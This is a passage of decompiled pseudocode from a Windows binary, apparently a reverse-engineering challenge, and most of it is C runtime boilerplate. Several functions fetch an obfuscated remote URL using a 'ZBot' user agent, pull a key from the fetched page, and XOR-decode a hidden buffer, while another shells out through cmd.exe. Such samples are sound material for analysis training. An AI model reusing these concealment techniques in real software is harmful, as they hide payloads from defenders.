  int v2;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a1);
  v1 = sub_40c2dd(&frame, a2, a3, a4, a5, a6, a7, a8, a9);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_40c50a(int a1, int a2, int a3, unsigned int a4, int a5, int a6, int a7)
{
  typedef struct {
    unsigned __int8 unknown_0[1039];
    int f_40f;
    int f_413;
    int f_417;
    int f_41b;
    int f_41f;
    int f_423;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  int v7;
  int v8;
  int v9;
  LocalFrame frame;

  if (a6 == 0) {
    // never ran
    a6 = *(int *)(*(int *)a1 + 4);
  }
  frame.f_423 = 0;
  *(__int64 *)((int)&frame + 0x41b) = a4;
  frame.f_417 = a3;
  v1 = (a7 != 0) * 8 + 1;
  frame.f_413 = v1;
  frame.f_40f = a6;
  v2 = MultiByteToWideChar(a6, v1, a3, frame.f_41b, frame.f_41f, 0);
  if (v2 != 0) {
    if (v2 < 1) {
      v3 = (int)&frame + 0x427;
      v4 = 0;
    }
    else if ((unsigned int)v2 > 0x7ffffff0) {
      v3 = (int)&frame + 0x427;
      v4 = 0;
    }
    else {
      v5 = v2 * 2;
      v6 = (unsigned int)v5 + 8;
      if (v6 > 1024) {
        frame.f_423 = v6;
        v4 = sub_401c2b(v6);
        if (v4 == 0) {
          v3 = (int)&frame + 0x427;
          goto LABEL_40c59c;
        }
        *(int *)v4 = 56797;
        v3 = (int)&frame + 0x427;
      }
      else {
        v3 = (int)((int)&frame + 0x427 - (int)v6 & 0xfffffff0U);
        if (v3 == 0) {
          v4 = v3;
          goto LABEL_40c59c;
        }
        *(int *)v3 = 52428;
        v4 = v3;
      }
      v4 += 8;
    }
LABEL_40c59c:
    if (v4 != 0) {
      v7 = v2 * 2;
      *(int *)(v3 - 4) = v7;
      *(__int64 *)(v3 - 12) = v4;
      sub_406850(*(int *)(v3 - 12),(unsigned __int8)*(int *)(v3 - 8), v7);
      *(int *)(v3 - 4) = v2;
      *(_DWORD *)(v3 - 8) = v4;
      *(_DWORD *)(v3 - 12) = a4;
      *(int *)(v3 - 16) = a3;
      *(int *)(v3 - 20) = 1;
      *(int *)(v3 - 24) = a6;
      v8 = MultiByteToWideChar(a6, 1, a3, a4, v4, v2);
      if (v8 == 0) {
        v9 = 0;
      }
      else {
        *(int *)(v3 - 4) = a5;
        *(int *)(v3 - 8) = v8;
        *(_DWORD *)(v3 - 12) = v4;
        *(int *)(v3 - 16) = a2;
        v9 = GetStringTypeW(a2, v4, v8, a5);
      }
      *(_DWORD *)(v3 - 4) = v4;
      sub_40b86f(v4);
      return v9;
    }
  }
  return 0;
}


int __cdecl sub_40c5f1(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a1);
  v1 = sub_40c50a(&frame, a2, a3, a4, a5, a6, a8);
  if (frame.f_c == 0) {
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_40d62f(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  LocalFrame frame;

  if (a3 == 0) {
    return 0;
  }
  sub_403bbb(&frame, 0, a4);
  if (a1 != 0 && a2 != 0) {
    if (a3 < 0x80000000U) {
      if (*(int *)(frame.f_0 + 20) != 0) {
        // never ran
        v1 = a1 - a2;
        while (true) {
          v2 = sub_40d996((unsigned int)*(_BYTE *)(v1 + a2),&frame);
          v3 = sub_40d996((unsigned int)*(_BYTE *)a2,&frame);
          a3--;
          a2++;
          if (a3 == 0 || (v2 == 0 || v2 != v3)) {
            v4 = v2 - v3;
            break;
          }
        }
      }
      else {
        v4 = sub_40dab0(a1, a2, a3);
      }
      if (frame.f_c == 0) {
        return v4;
      }
      v5 = frame.f_8 + 112;
      *(int *)v5 &= 0xfffffffdU;
      return v4;
    }
    v6 = sub_402f63();
    *(int *)v6 = 22;
    sub_403248();
    if (frame.f_c != 0) {
      // never ran
      v7 = frame.f_8 + 112;
      *(int *)v7 &= 0xfffffffdU;
    }
    return 0x7fffffff;
  }
  v8 = sub_402f63();
  *(int *)v8 = 22;
  sub_403248();
  if (frame.f_c != 0) {
    // never ran
    v9 = frame.f_8 + 112;
    *(int *)v9 &= 0xfffffffdU;
  }
  return 0x7fffffff;
}


int __cdecl sub_40d860(void)
{

  return sub_40aed0();
}


int __cdecl sub_40dab0(int a1, int a2, int a3)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  unsigned __int8 v3;

  if (a3 == 0) {
    return a3;
  }
  while (true) {
    v1 = *(_BYTE *)a1;
    v2 = *(_BYTE *)a2;
    if (v1 == 0) {
      break;
    }
    v1 = *(_BYTE *)a1;
    v2 = *(_BYTE *)a2;
    if (v2 == 0) {
      goto LABEL_40dafb;
    }
    if (v1 >= 'A' && v1 <= 'Z') {
      v1 += 32;
    }
    if (v2 >= 'A' && v2 <= 'Z') {
      v2 += 32;
    }
    if (v1 != v2) {
      v3 = v1 < v2;
      goto LABEL_40db01;
    }
    a3--;
    a1++;
    a2++;
    if (a3 == 0) {
      goto LABEL_40dafb;
    }
  }
LABEL_40dafb:
  if (v1 == v2) {
    return 0;
  }
  v3 = v1 < v2;
LABEL_40db01:
  if (v3 != 0) {
    return -1;
  }
  return 1;
}

// 0xdbb0 is the import RtlUnwind


int __cdecl sub_406e63(void)
{
  int v1;
  int v2;

  v1 = sub_4087ce(32, 4);
  v2 = EncodePointer(v1);
  dword_51b32c = v2;
  dword_51b328 = v2;
  if (v1 == 0) {
    // never ran
    return 24;
  }
  *(int *)v1 = 0;
  return 0;
}


int __cdecl sub_40b4a6(void)
{
  int v1;

  v1 = IsProcessorFeaturePresent(10);
  dword_51a1ec = v1;
  return 0;
}


int __cdecl sub_406f75(void)
{

  SetUnhandledExceptionFilter(sub_406f33);
  return 0;
}


int __cdecl sub_4017a0(void)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    unsigned __int16 f_10;
    unsigned __int8 f_12;
    unsigned __int8 unknown_13[1];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  unsigned int count;
  unsigned int v5;
  unsigned int v6;
  int v7;
  _BYTE var_1AC [400];
  LocalFrame frame;

  WS2_32_115(514, var_1AC);
  memcpy((char *)(int)&frame,"e.root-servers.net", 19);
  v1 = WS2_32_52(&frame);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  if (*(_WORD *)(v1 + 8) != 2) {
    // never ran
    return 1;
  }
  v2 = WS2_32_12(*(int *)*(int *)*(int *)(v1 + 12));
  v3 = v2;
  while (*(_BYTE *)v3 != 0) {
    // never ran
    v3++;
  }
  count = dword_519438;
  v5 = (unsigned int)v3 - (unsigned int)v2;
  for (v6 = 0; v6 < count; v6++) {
    // never ran
    v7 = (int)(v6 % v5) + v2;
    *(_BYTE *)(v6 + (int)&byte_4131f8) ^= *(_BYTE *)v7;
  }
  return 1;
}


int __cdecl sub_4018a0(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  unsigned int count;
  unsigned int v11;
  unsigned int v12;
  int var_1084;
  _BYTE var_1080 [4096];
  int var_80 [27];
  int var_14 [3];

  v1 = InternetOpenW("ZBot", 1, 0, 0, 0);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  var_80[0] = 0x740068;
  var_80[1] = 0x700074;
  var_80[2] = 0x3a0073;
  var_80[3] = 0x2f002f;
  var_80[4] = 7798900;
  var_80[5] = 0x740069;
  var_80[6] = 0x650074;
  var_80[7] = 0x2e0072;
  var_80[8] = 0x6f0063;
  var_80[9] = 0x2f006d;
  var_80[10] = 0x690046;
  var_80[11] = 0x650072;
  var_80[12] = 0x790045;
  var_80[13] = 0x2f0065;
  var_80[14] = 0x740073;
  var_80[15] = 0x740061;
  var_80[16] = 0x730075;
  var_80[17] = 0x34002f;
  var_80[18] = 0x340038;
  var_80[19] = 0x330030;
  var_80[20] = 0x350033;
  var_80[21] = 0x350031;
  var_80[22] = 0x330035;
  var_80[23] = 0x310038;
  var_80[24] = 0x360031;
  var_80[25] = 0x300036;
  var_80[26] = 56;
  v2 = InternetOpenUrlW(v1, var_80, 0, 0, 0x400100, 0);
  if (v2 == 0) {
    // never ran
    return 0;
  }
  var_1084 = 0;
  v3 = 0;
  v4 = 0;
  do {
    // never ran
    InternetReadFile(v2, var_1080, 4096,&var_1084);
    v5 = sub_4026f0(v3 + var_1084);
    sub_405aa0();
    sub_405aa0();
    sub_4020e4(v4);
    v6 = var_1084;
    v3 += v6;
    v4 = v5;
  } while (v6 != 0);
  memcpy((char *)(int)var_14,"Secluded Hi", 12);
  v7 = sub_401cc0(v5, var_14);
  if (v7 != 0) {
    // never ran
    v8 = sub_401c2b(8);
    *(int *)v8 = 0;
    *(int *)(v8 + 4) = 0;
    sub_401e30(v8, v7 + 11, 7);
    for (v9 = v8; *(_BYTE *)v9 != 0; v9++) {
    }
    count = dword_519438;
    v11 = (unsigned int)v9 - (unsigned int)v8;
    for (v12 = 0; v12 < count; v12++) {
      *(_BYTE *)(v12 + (int)&byte_4131f8) ^= *(_BYTE *)(v12 % v11 + v8);
    }
  }
  InternetCloseHandle(v2);
  InternetCloseHandle(v1);
  return 1;
}


int __cdecl sub_401cc0(unsigned int a1, int a2)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  unsigned __int8 v3;
  unsigned int v4;
  unsigned int v5;
  unsigned int v6;
  unsigned int v7;
  unsigned int v8;
  unsigned int v9;
  int v10;
  int v11;
  unsigned __int8 v12;
  int v13;
  unsigned __int8 v14;
  int v15;
  unsigned __int8 v16;

  v1 = *(_BYTE *)a2;
  if (v1 == 0) {
    // never ran
    return a1;
  }
  v2 = *(_BYTE *)(a2 + 1);
  if (v2 == 0) {
    // never ran
    while ((a1 & 3) != 0) {
      v3 = *(_BYTE *)a1;
      if (v3 == v1) {
        return a1;
      }
      a1++;
      if (v3 == 0) {
        return 0;
      }
    }
    v4 = (unsigned int)v1 | (unsigned int)v1 << 8;
    v5 = v4 << 16 | v4;
    while (true) {
      v6 = *(_DWORD *)a1;
      v7 = v6 ^ v5;
      v8 = v6 + 0x7efefeff;
      v9 = ~v6 ^ v8;
      v10 = (int)a1 + 4;
      if (((v7 ^ v7 + 0x7efefeff) & 0x81010100U) != -0x7efeff00) {
        v11 = *(int *)a1;
        if ((unsigned __int8)v11 == v1) {
          return a1;
        }
        if ((unsigned __int8)v11 == 0) {
          break;
        }
        if ((unsigned __int8)((unsigned int)v11 >> 8) == v1) {
          return a1 + 1;
        }
        if ((unsigned __int8)((unsigned int)v11 >> 8) == 0) {
          break;
        }
        if ((unsigned __int8)((unsigned int)v11 >> 16) == v1) {
          return a1 + 2;
        }
        if ((unsigned __int8)((unsigned int)v11 >> 16) == 0) {
          break;
        }
        if ((unsigned __int8)((unsigned int)v11 >> 24) == v1) {
          return a1 + 3;
        }
        a1 = v10;
        if ((unsigned __int8)((unsigned int)v11 >> 24) == 0) {
          break;
        }
      }
      else {
        a1 = v10;
        if ((v9 & 0x81010100U) != 0 && ((v9 & 0x1010100) != 0 || (v8 & 0x80000000U) == 0)) {
          break;
        }
      }
    }
    return 0;
  }
  while (true) {
    // never ran
    v12 = *(_BYTE *)a1;
    v13 = (int)a1 + 1;
    if (v12 == v1) {
      a1 = v13;
      goto LABEL_401cfe;
    }
    if (v12 == 0) {
      break;
    }
LABEL_401ceb:
    v14 = *(_BYTE *)v13;
    v13++;
LABEL_401cf0:
    if (v14 != v1) {
      if (v14 != 0) {
        goto LABEL_401ceb;
      }
      return 0;
    }
    a1 = v13;
LABEL_401cfe:
    v14 = *(_BYTE *)a1;
    v13 = (int)a1 + 1;
    if (v14 != v2) {
      goto LABEL_401cf0;
    }
    v15 = a2;
    while (true) {
      if (*(_BYTE *)(v15 + 2) == 0) {
        return a1 - 1;
      }
      if (*(_BYTE *)v13 != *(_BYTE *)(v15 + 2)) {
        break;
      }
      v16 = *(_BYTE *)(v15 + 3);
      if (v16 == 0) {
        return a1 - 1;
      }
      if (v16 != *(_BYTE *)(v13 + 1)) {
        break;
      }
      v15 += 2;
      v13 += 2;
    }
  }
  return 0;
}


int __cdecl sub_401d46(int a1, unsigned int a2)
{
  typedef struct {
    unsigned __int8 unknown_0[20];
    int f_14;
    int f_18;
    int f_1c;
    int f_20;
    int f_24;
  } LocalFrame;
  typedef struct {
    int f_0;
    int f_4;
    __int64 f_8;
  } LocalFrame2;
  int v1;
  int v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  LocalFrame frame;
  LocalFrame2 frame2;
  int var_8;

  frame.f_24 = (int)"COMSPEC";
  *(__int64 *)((int)&frame + 0x1c) = (unsigned int)&var_8;
  var_8 = 0;
  v1 = sub_40385f();
  if (v1 == 0) {
    // never ran
    v2 = (int)&frame + 0x28;
  }
  else {
    // never ran
    if (v1 != 22) {
      v2 = (int)&frame + 0x28;
    }
    else {
      frame.f_24 = 0;
      frame.f_20 = 0;
      frame.f_1c = 0;
      frame.f_18 = 0;
      v2 = (int)&frame + 0x14;
      *(int *)v2 = 0;
      sub_4031f6();
    }
  }
  v3 = (unsigned int)var_8;
  frame2.f_0 = v3;
  if (a2 != 0) {
    // never ran
    v4 = v2 - 4;
    *(int *)v4 = a1;
    frame2.f_4 = (int)"/c";
    frame2.f_8 = a2;
    if (v3 != 0) {
      v5 = sub_402f63();
      v6 = *(int *)v5;
      v7 = sub_402f63();
      *(int *)v7 = 0;
      *(__int64 *)(v2 - 12) = (unsigned int)&frame2;
      *(int *)(v2 - 16) = frame2.f_0;
      *(int *)(v2 - 20) = 0;
      v8 = sub_403570();
      v4 = v2 - 4;
      v9 = sub_402f63();
      if (v8 != -1) {
        *(int *)v9 = v6;
        goto LABEL_401e13;
      }
      if (*(int *)v9 != 2) {
        v10 = sub_402f63();
        if (*(int *)v10 != 13) {
          goto LABEL_401e13;
        }
      }
      v11 = sub_402f63();
      *(int *)v11 = v6;
    }
    *(__int64 *)(v4 - 8) = (unsigned int)&frame2;
    *(int *)(v4 - 12) = (int)"cmd.exe";
    *(int *)(v4 - 16) = 0;
    frame2.f_0 = (int)"cmd.exe";
    v8 = sub_403292();
LABEL_401e13:
    v2 = v4 + 4;
  }
  else {
    // never ran
    if (v3 == 0) {
      v8 = 0;
    }
    else {
      *(__int64 *)(v2 - 8) = v3;
      v12 = sub_403759(*(int *)(v2 - 8),*(int *)(v2 - 4));
      v8 = -(unsigned int)(v12 != 0) + 1;
    }
  }
  v13 = var_8;
  *(int *)(v2 - 4) = v13;
  sub_403258(v13);
  return v8;
}


int __cdecl sub_401e30(int a1, unsigned int a2, unsigned int a3)
{
  unsigned int v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned int v5;

  if (a3 == 0) {
    // never ran
    return a1;
  }
  if ((a2 & 3) != 0) {
    // never ran
    v1 = a1;
    while ((a2 & 3) != 0) {
      v2 = *(_BYTE *)a2;
      *(_BYTE *)v1 = v2;
      v1++;
      a3--;
      if (a3 == 0) {
        return a1;
      }
      a2++;
      if (v2 == 0) {
        while ((v1 & 3) != 0) {
          *(_BYTE *)v1 = v2;
          a3--;
          v1++;
          if (a3 == 0) {
            return a1;
          }
        }
        v3 = (int)(a3 >> 2);
        if (v3 != 0) {
          goto LABEL_401f37;
        }
        goto LABEL_401ec3;
      }
    }
    v4 = (int)(a3 >> 2);
    if (v4 == 0) {
      goto LABEL_401e7e;
    }
  }
  else {
    // never ran
    v4 = (int)(a3 >> 2);
    if (v4 == 0) {
      v1 = a1;
      goto LABEL_401e83;
    }
    v1 = a1;
  }
  do {
    // never ran
    v5 = *(_DWORD *)a2;
    a2 += 4;
    if (((v5 ^ v5 + 0x7efefeff) & 0x81010100U) != -0x7efeff00) {
      if ((unsigned __int8)v5 == 0) {
        *(int *)v1 = 0;
      }
      else if ((unsigned __int8)(v5 >> 8) == 0) {
        *(int *)v1 = (unsigned __int8)v5;
      }
      else if ((v5 & 0xff0000) == 0) {
        *(int *)v1 = (unsigned __int16)v5;
      }
      else {
        if ((v5 & 0xff000000U) != 0) {
          goto LABEL_401ed5;
        }
        *(_DWORD *)v1 = v5;
      }
      v1 += 4;
      v3 = v4 - 1;
      if (v3 == 0) {
        goto LABEL_401f43;
      }
      goto LABEL_401f37;
    }
LABEL_401ed5:
    *(_DWORD *)v1 = v5;
    v1 += 4;
    v4--;
  } while (v4 != 0);
LABEL_401e7e:
  a3 &= 3;
  if (a3 == 0) {
    // never ran
    return a1;
  }
  goto LABEL_401e83;
LABEL_401f37:
  do {
    // never ran
    *(int *)v1 = 0;
    v1 += 4;
    v3--;
  } while (v3 != 0);
LABEL_401f43:
  a3 &= 3;
  if (a3 == 0) {
    // never ran
    return a1;
  }
  v2 = 0;
  goto LABEL_401ec3;
LABEL_401e83:
  while (true) {
    // never ran
    v2 = *(_BYTE *)a2;
    *(_BYTE *)v1 = v2;
    v1++;
    if (v2 == 0) {
      break;
    }
    a3--;
    a2++;
    if (a3 == 0) {
      return a1;
    }
  }
LABEL_401ec8:
  a3--;
  if (a3 == 0) {
    // never ran
    return a1;
  }
LABEL_401ec3:
  *(_BYTE *)v1 = v2;
  v1++;
  goto LABEL_401ec8;
}


int __cdecl sub_4020c3(int a1)
{

  return sub_403a80(*(int *)(a1 + 8));
}


int __cdecl sub_4020cd(void)
{

  return sub_402011();
}


void __cdecl sub_4020e4(int a1)
{

  sub_403258(a1);
  return;
}


int __cdecl sub_4020ef(int a1, unsigned int a2, unsigned int a3, int a4)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  unsigned int v8;
  int v9;
  unsigned int v10;
  int v11;
  int v12;

  if (a2 != 0 && a3 != 0) {
    // never ran
    if (a4 != 0 && (a1 != 0 && a3 <= 0xffffffffU / a2)) {
      v1 = a2 * a3;
      if ((*(int *)(a4 + 12) & 0x10c) == 0) {
        v2 = 4096;
      }
      else {
        v2 = *(int *)(a4 + 24);
      }
      v3 = v1;
      while (true) {
        if (v3 == 0) {
          return a3;
        }
        v4 = *(int *)(a4 + 12) & 0x108;
        if (v4 != 0) {
          v5 = *(int *)(a4 + 4);
          if (v5 != 0) {
            if (v5 < 0) {
              *(int *)(a4 + 12) |= 32;
              break;
            }
            if (v3 < (unsigned int)v5) {
              v5 = v3;
            }
            sub_405aa0();
            *(int *)(a4 + 4) -= v5;
            *(int *)a4 += v5;
            v3 -= v5;
            a1 += v5;
            continue;
          }
        }
        if (v3 < v2) {
          v6 = sub_404fb2((int)*(char *)a1, a4);
          if (v6 == -1) {
            break;
          }
          a1++;
          v2 = *(_DWORD *)(a4 + 24);
          v3--;
          if ((int)v2 > 0) {
            continue;
          }
          v2 = 1;
          continue;
        }
        if (v4 != 0) {
          v7 = sub_40590d(a4);
          if (v7 != 0) {
            break;
          }
        }
        if (v2 == 0) {
          v8 = v3;
        }
        else {
          v8 = v3 - v3 % v2;
        }
        v9 = sub_4058e7(a4);
        v10 = sub_405813(v9, a1, v8);
        if (v10 != -1) {
          if (v8 < v10) {
            v11 = v8;
          }
          else {
            v11 = v10;
          }
          v3 -= (unsigned int)v11;
          if (v10 >= v8) {
            a1 += v11;
            continue;
          }
        }
        *(int *)(a4 + 12) |= 32;
        return (v1 - v3) / a2;
      }
      return (v1 - v3) / a2;
    }
    v12 = sub_402f63();
    *(int *)v12 = 22;
    sub_403248();
  }
  return 0;
}


int __cdecl sub_4022b6(int a1)
{

  return sub_403a80(*(int *)(a1 + 20));
}


int __cdecl sub_40256f(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 != 0) {
    // never ran
    if ((unsigned __int8)(*(_BYTE *)(a1 + 12) & 0x83) == 0) {
      v1 = -1;
    }
    else {
      v1 = sub_40590d(a1);
      sub_406bc9(a1);
      v2 = sub_4058e7(a1);
      v3 = sub_406b05(v2);
      if (v3 > -1) {
        v4 = *(int *)(a1 + 28);
        if (v4 != 0) {
          sub_403258(v4);
          *(int *)(a1 + 28) = 0;
        }
      }
      else {
        v1 = -1;
      }
    }
    *(int *)(a1 + 12) = 0;
    return v1;
  }
  v5 = sub_402f63();
  *(int *)v5 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_4025dc(int a1)
{
  int v1;
  int v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != 0) {
    // never ran
    if ((unsigned __int8)(*(_BYTE *)(a1 + 12) & 0x40) == 0) {
      sub_403a0d(a1);
      v1 = sub_40256f(a1);
      sub_402648(a1);
    }
    else {
      *(int *)(a1 + 12) = 0;
      v1 = -1;
    }
    return v1;
  }
  v2 = sub_402f63();
  *(int *)v2 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_402648(int a1)
{

  return sub_403a80(a1);
}


int __cdecl sub_4026f0(int a1)
{
  int v1;
  int v2;
  int var_14_1;
  int var_8;

  do {
    // never ran
    v1 = sub_401c2b(a1);
    if (v1 != 0) {
      return v1;
    }
    v2 = sub_402fbb(a1);
  } while (v2 != 0);
  if ((unsigned __int8)(*(_BYTE *)&dword_519470 & 1) == 0) {
    // never ran
    dword_519470 |= 1;
    var_8 = (int)"bad allocation";
    sub_406c68(&dword_519464, 0,&var_8, 1);
    dword_519464[0] = (int)&off_40e1d4;
    sub_406ed0(sub_40dbb6);
  }
  sub_406d57(&var_14_1, 0,&dword_519464);
  var_14_1 = (int)&off_40e1d4;
  sub_406ee7(&var_14_1,&byte_4104ac);
}


void __cdecl sub_402770(int a1)
{

  if (dword_51947c != 2) {
    // never ran
    sub_402eca();
  }
  sub_402d1b(a1);
  sub_402a35(255);
  return;
}


int __cdecl sub_402a0a(int a1)
{
  int module;
  int procedure_address;

  module = GetModuleHandleW(&byte_40e204);
  if (module == 0) {
    // never ran
    return module;
  }
  procedure_address = GetProcAddress(module,"CorExitProcess");
  if (procedure_address == 0) {
    // never ran
    return procedure_address;
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))procedure_address)(0, 0, a1);
}


void __cdecl sub_402a35(int a1)
{

  sub_402a0a(a1);
  ExitProcess(a1);
}


void __cdecl sub_402c78(int a1)
{

  if (*(int *)(a1 + 16) == 0) {
    // never ran
    return;
  }
  sub_407cde(8);
  return;
}


int __cdecl sub_402c8d(void)
{

  return sub_402b4d();
}


int __cdecl sub_402ca3(void)
{

  return sub_402b4d();
}


int __cdecl sub_402cb9(void)
{

  return sub_402b4d();
}


void __cdecl sub_402cd7(int a1)
{

  sub_402eca();
  sub_402d1b(a1);
  sub_402ca3();
}


int __cdecl sub_402cf5(int a1)
{
  unsigned int v1;

  for (v1 = 0; v1 < 22; v1++) {
    // never ran
    if (a1 == *(int *)(v1 * 8 + (int)&dword_40eaa0)) {
      return *(int *)(v1 * 8 + (int)&unk_40eaa4);
    }
  }
  return 0;
}


int __cdecl sub_402d1b(int a1)
{
  typedef struct {
    unsigned __int8 unknown_0[768];
    int f_300;
    int f_304;
    int f_308;
    int f_30c;
    int f_310;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int length;
  int v8;
  unsigned int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  unsigned int index;
  int v21;
  int v22;
  LocalFrame frame;
  int var_200;
  unsigned __int8 var_1FC [500];

  frame.f_310 = a1;
  v1 = sub_402cf5(a1);
  var_200 = v1;
  if (v1 == 0) {
    // never ran
    return v1;
  }
  frame.f_310 = 3;
  v2 = sub_408587(3);
  if (v2 != 1) {
    // never ran
    frame.f_310 = 3;
    v3 = sub_408587(3);
    if (v3 != 0 || dword_412038 != 1) {
      if (a1 == 252) {
        return v3;
      }
      frame.f_310 = (int)&byte_40ebdc;
      frame.f_30c = 788;
      frame.f_308 = (int)&byte_5197d8;
      v4 = sub_408524(&byte_5197d8, 788,&byte_40ebdc);
      if (v4 != 0) {
        frame.f_310 = 0;
        frame.f_30c = 0;
        frame.f_308 = 0;
        frame.f_304 = 0;
        v5 = (int)&frame + 0x300;
        *(int *)v5 = 0;
        v6 = 0;
        goto LABEL_402de0;
      }
      frame.f_310 = 260;
      frame.f_30c = (int)&byte_51980a;
      frame.f_308 = 0;
      word_519a12 = 0;
      length = GetModuleFileNameW(0,&byte_51980a, 260);
      if (length != 0) {
        v5 = (int)&frame + 0x314;
        a1 = (int)&byte_51980a;
        v6 = 763;
        goto LABEL_402de5;
      }
      frame.f_310 = (int)&byte_40ebac;
      frame.f_30c = 763;
      frame.f_308 = (int)&byte_51980a;
      v8 = sub_408524(&byte_51980a, 763,&byte_40ebac);
      v5 = (int)&frame + 0x314;
      if (v8 == 0) {
        a1 = (int)&byte_51980a;
        v6 = 763;
        goto LABEL_402de5;
      }
      a1 = (int)&byte_51980a;
      v6 = 763;
LABEL_402dd9:
      *(int *)(v5 - 4) = 0;
      *(int *)(v5 - 8) = 0;
      *(int *)(v5 - 12) = 0;
      *(int *)(v5 - 16) = 0;
      v5 -= 20;
      *(int *)v5 = 0;
LABEL_402de0:
      sub_4031f6();
LABEL_402de5:
      *(int *)(v5 - 4) = a1;
      v9 = sub_408509(a1);
      if (v9 + 1 >= 61) {
        *(int *)(v5 - 4) = a1;
        v10 = sub_408509(a1);
        v11 = v10 * 2 + (int)&byte_519794;
        *(int *)(v5 - 8) = 3;
        *(int *)(v5 - 12) = (int)&byte_40eba4;
        v6 -= v11 - a1 >> 1;
        *(int *)(v5 - 16) = v6;
        *(int *)(v5 - 20) = v11;
        v12 = sub_40843c(v11, v6,&byte_40eba4, 3);
        v13 = (int)(unsigned int)_alloca(1536);
        if (v12 != 0) {
          v5 = v13 + 768;
          goto LABEL_402dd9;
        }
      }
      *(int *)(v5 - 4) = (int)&byte_40eb9c;
      *(int *)(v5 - 8) = 788;
      *(int *)(v5 - 12) = (int)&byte_5197d8;
      v14 = sub_4083c7(&byte_5197d8, 788,&byte_40eb9c);
      v15 = (int)(unsigned int)_alloca(1536);
      if (v14 != 0) {
        v5 = v15 + 768;
        a1 = 788;
        goto LABEL_402dd9;
      }
      v16 = var_200;
      *(int *)(v5 - 4) = v16;
      *(int *)(v5 - 8) = 788;
      *(int *)(v5 - 12) = (int)&byte_5197d8;
      v17 = sub_4083c7(&byte_5197d8, 788, v16);
      v18 = (int)(unsigned int)_alloca(1536);
      if (v17 != 0) {
        v5 = v18 + 768;
        a1 = 788;
        goto LABEL_402dd9;
      }
      *(int *)(v5 - 4) = 73744;
      *(int *)(v5 - 8) = (int)&byte_40eb50;
      *(int *)(v5 - 12) = (int)&byte_5197d8;
      return sub_40825b();
    }
  }
  frame.f_310 = -12;
  v19 = GetStdHandle(-12);
  if (v19 == 0 || v19 == -1) {
    // never ran
    return v19;
  }
  for (index = 0; index < 500; index++) {
    // never ran
    v21 = v1 + (int)index * 2;
    var_1FC[index] = *(_BYTE *)v21;
    if (*(_WORD *)v21 == 0) {
      break;
    }
  }
  *(__int64 *)((int)&frame + 0x30c) = (unsigned int)&var_200;
  frame.f_308 = (int)var_1FC;
  var_1FC[499] = 0;
  v22 = sub_4081d0(var_1FC);
  frame.f_308 = v22;
  frame.f_304 = (int)var_1FC;
  frame.f_300 = v19;
  return WriteFile(v19, var_1FC, v22, frame.f_30c, frame.f_310);
}


int __cdecl sub_402eca(void)
{
  int v1;
  int v2;

  v1 = sub_408587(3);
  if (v1 != 1) {
    // never ran
    v2 = sub_408587(3);
    if (v2 != 0 || dword_412038 != 1) {
      return v2;
    }
  }
  sub_402d1b(252);
  return sub_402d1b(255);
}


int __cdecl sub_402f21(unsigned int a1)
{
  unsigned int v1;

  for (v1 = 0; v1 < 45; v1++) {
    // never ran
    if (a1 == *(int *)(v1 * 8 + (int)&dword_412048)) {
      return *(int *)(v1 * 8 + (int)&unk_41204c);
    }
  }
  if (a1 < 19 || a1 > 36) {
    // never ran
    return (-(unsigned int)(a1 < 188 || a1 > 202) & 0xe) + 8;
  }
  return 13;
}


int __cdecl sub_402f63(void)
{
  int v1;

  v1 = sub_40785d();
  if (v1 != 0) {
    // never ran
    return v1 + 8;
  }
  return (int)&byte_4121b0;
}


int __cdecl sub_402f76(void)
{
  int v1;

  v1 = sub_40785d();
  if (v1 != 0) {
    // never ran
    return v1 + 12;
  }
  return (int)&byte_4121b4;
}


int __cdecl sub_402f89(int a1)
{
  int v1;
  int v2;
  int v3;

  v1 = sub_402f76();
  *(int *)v1 = a1;
  v2 = sub_402f21(a1);
  v3 = sub_402f63();
  *(int *)v3 = v2;
  return v3;
}


int __cdecl sub_402fbb(int a1)
{
  int v1;
  int v2;

  v1 = DecodePointer(dword_519e04);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = (int)(*(code *)v1)(a1);
  if (v2 == 0) {
    // never ran
    return 0;
  }
  return 1;
}


int __cdecl sub_403000(unsigned int a1, unsigned __int8 a2)
{
  unsigned __int8 v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  unsigned int v5;
  unsigned int v6;
  unsigned int v7;
  int v8;
